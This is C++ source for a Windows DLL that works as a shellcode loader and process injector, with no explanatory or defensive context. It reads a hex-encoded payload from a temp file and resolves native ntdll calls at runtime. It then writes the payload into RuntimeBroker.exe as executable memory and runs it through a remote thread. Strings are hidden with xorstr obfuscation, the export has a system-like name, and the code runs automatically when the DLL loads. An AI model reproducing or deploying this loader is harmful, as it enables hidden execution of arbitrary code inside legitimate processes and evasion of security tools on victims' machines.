#include <windows.h>  
#include <stdio.h> 
#include <psapi.h>
#include <string>
#include <vector>
#include <fstream>
#include <cstdlib>
#include "xorstr.hpp"


#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

typedef struct _CLIENT_ID {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} CLIENT_ID, * PCLIENT_ID;

typedef struct _LSA_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING, * PUNICODE_STRING;

typedef struct _OBJECT_ATTRIBUTES {
    ULONG Length;
    HANDLE RootDirectory;
    PUNICODE_STRING ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
} OBJECT_ATTRIBUTES, * POBJECT_ATTRIBUTES;


typedef NTSTATUS(NTAPI* NtOpenProcess_t)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PCLIENT_ID);
typedef NTSTATUS(NTAPI* NtAllocateVirtualMemory_t)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS(NTAPI* NtWriteVirtualMemory_t)(HANDLE, PVOID, PVOID, SIZE_T, PULONG);
typedef NTSTATUS(NTAPI* NtCreateThreadEx_t)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef NTSTATUS(NTAPI* NtWaitForSingleObject_t)(HANDLE, BOOLEAN, PLARGE_INTEGER);

void InitializeObjectAttributes(
    POBJECT_ATTRIBUTES pObjectAttributes,
    PUNICODE_STRING pObjectName,
    ULONG Attributes,
    HANDLE RootDirectory,
    PVOID SecurityDescriptor
) {
    if (pObjectAttributes == NULL) return;
    pObjectAttributes->Length = sizeof(OBJECT_ATTRIBUTES);
    pObjectAttributes->RootDirectory = RootDirectory;
    pObjectAttributes->ObjectName = pObjectName;
    pObjectAttributes->Attributes = Attributes;
    pObjectAttributes->SecurityDescriptor = SecurityDescriptor;
    pObjectAttributes->SecurityQualityOfService = NULL;
}


static std::string GetWorkDirectory() {
    char buf[MAX_PATH] = {};
    GetTempPathA(MAX_PATH, buf);
    return buf;
}

static std::vector<BYTE> LoadPayload(const std::string& filename) {
    std::vector<BYTE> data;
    std::string path = GetWorkDirectory() + filename;
    std::ifstream f(path);
    if (!f.is_open()) return data;

    std::string raw, line;
    while (std::getline(f, line)) raw += line;
    f.close();

    size_t s = raw.find('"'), e = raw.rfind('"');
    if (s == std::string::npos || e == std::string::npos || s >= e) return data;
    std::string hex = raw.substr(s + 1, e - s - 1);

    for (size_t i = 0; i + 3 < hex.size(); ) {
        if (hex[i] == '\\' && hex[i + 1] == 'x') {
            data.push_back((BYTE)strtol(hex.substr(i + 2, 2).c_str(), nullptr, 16));
            i += 4;
        }
        else {
            i++;
        }
    }
    return data;
}

DWORD GetProcessIdByName(const wchar_t* processName) {
    DWORD processIds[1024];
    DWORD bytesReturned;
    DWORD processCount;

    if (!EnumProcesses(processIds, sizeof(processIds), &bytesReturned)) {
        wprintf(L"Failed to enumerate processes. Error: %lu\n", GetLastError());
        return 0;
    }

    processCount = bytesReturned / sizeof(DWORD);
    for (DWORD i = 0; i < processCount; ++i) {
        if (processIds[i] == 0) continue;
        HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, processIds[i]);
        if (hProcess) {
            WCHAR processNameBuffer[MAX_PATH];
            if (GetModuleFileNameEx(hProcess, NULL, processNameBuffer, MAX_PATH)) {
                if (wcsstr(processNameBuffer, processName) != NULL) {
                    CloseHandle(hProcess);
                    return processIds[i];
                }
            }
            CloseHandle(hProcess);
        }
    }

  
    return 0;
}

extern "C" __declspec(dllexport) void CALLBACK WinHTTPSMain(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow)
{
    std::vector<BYTE> shellcodeVec = LoadPayload(xorstr_("ff8507e0-8b3b-459c-9850-d6206ebd636d.tmp"));
    if (shellcodeVec.empty()) {
        return;
    }

    PVOID shellcode = shellcodeVec.data();
    SIZE_T shellcodeSize = shellcodeVec.size();

    HMODULE ntdll = GetModuleHandleA(xorstr_("ntdll.dll"));

    NtOpenProcess_t NtOpenProcess = (NtOpenProcess_t)GetProcAddress(ntdll, xorstr_("NtOpenProcess"));
    NtAllocateVirtualMemory_t NtAllocateVirtualMemory = (NtAllocateVirtualMemory_t)GetProcAddress(ntdll, xorstr_("NtAllocateVirtualMemory"));
    NtWriteVirtualMemory_t NtWriteVirtualMemory = (NtWriteVirtualMemory_t)GetProcAddress(ntdll, xorstr_("NtWriteVirtualMemory"));
    NtCreateThreadEx_t NtCreateThreadEx = (NtCreateThreadEx_t)GetProcAddress(ntdll, xorstr_("NtCreateThreadEx"));
    NtWaitForSingleObject_t NtWaitForSingleObject = (NtWaitForSingleObject_t)GetProcAddress(ntdll, xorstr_("NtWaitForSingleObject"));

    if (!NtOpenProcess || !NtAllocateVirtualMemory || !NtWriteVirtualMemory ||
        !NtCreateThreadEx || !NtWaitForSingleObject) {
        return;
    }

    const wchar_t* processName = xorstr_(L"Runtimebroker.exe");
    DWORD pid = GetProcessIdByName(processName);
    if (pid == 0) {
        return;
    }

    HANDLE hProcess = NULL;
    CLIENT_ID clientId = { 0 };
    clientId.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    clientId.UniqueThread = NULL;

    OBJECT_ATTRIBUTES objAttr;
    InitializeObjectAttributes(&objAttr, NULL, 0, NULL, NULL);

    NTSTATUS status = NtOpenProcess(&hProcess, PROCESS_ALL_ACCESS, &objAttr, &clientId);
    if (!NT_SUCCESS(status)) {
        return;
    }

    PVOID allocBuffer = NULL;
    status = NtAllocateVirtualMemory(hProcess, &allocBuffer, 0, &shellcodeSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!NT_SUCCESS(status)) {
        CloseHandle(hProcess);
        return;
    }

    SIZE_T bytesWritten = 0;
    status = NtWriteVirtualMemory(hProcess, allocBuffer, shellcode, shellcodeSize, (PULONG)bytesWritten);
    if (!NT_SUCCESS(status)) {
        CloseHandle(hProcess);
        return;
    }

    HANDLE hThread = NULL;
    status = NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, hProcess, allocBuffer, NULL, FALSE, 0, 0, 0, NULL);
    if (!NT_SUCCESS(status)) {
        CloseHandle(hProcess);
        return;
    }

    NtWaitForSingleObject(hThread, FALSE, NULL);

    CloseHandle(hThread);
    CloseHandle(hProcess);
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:
        DisableThreadLibraryCalls(hModule);
        CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)WinHTTPSMain, NULL, 0, NULL);
        break;
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}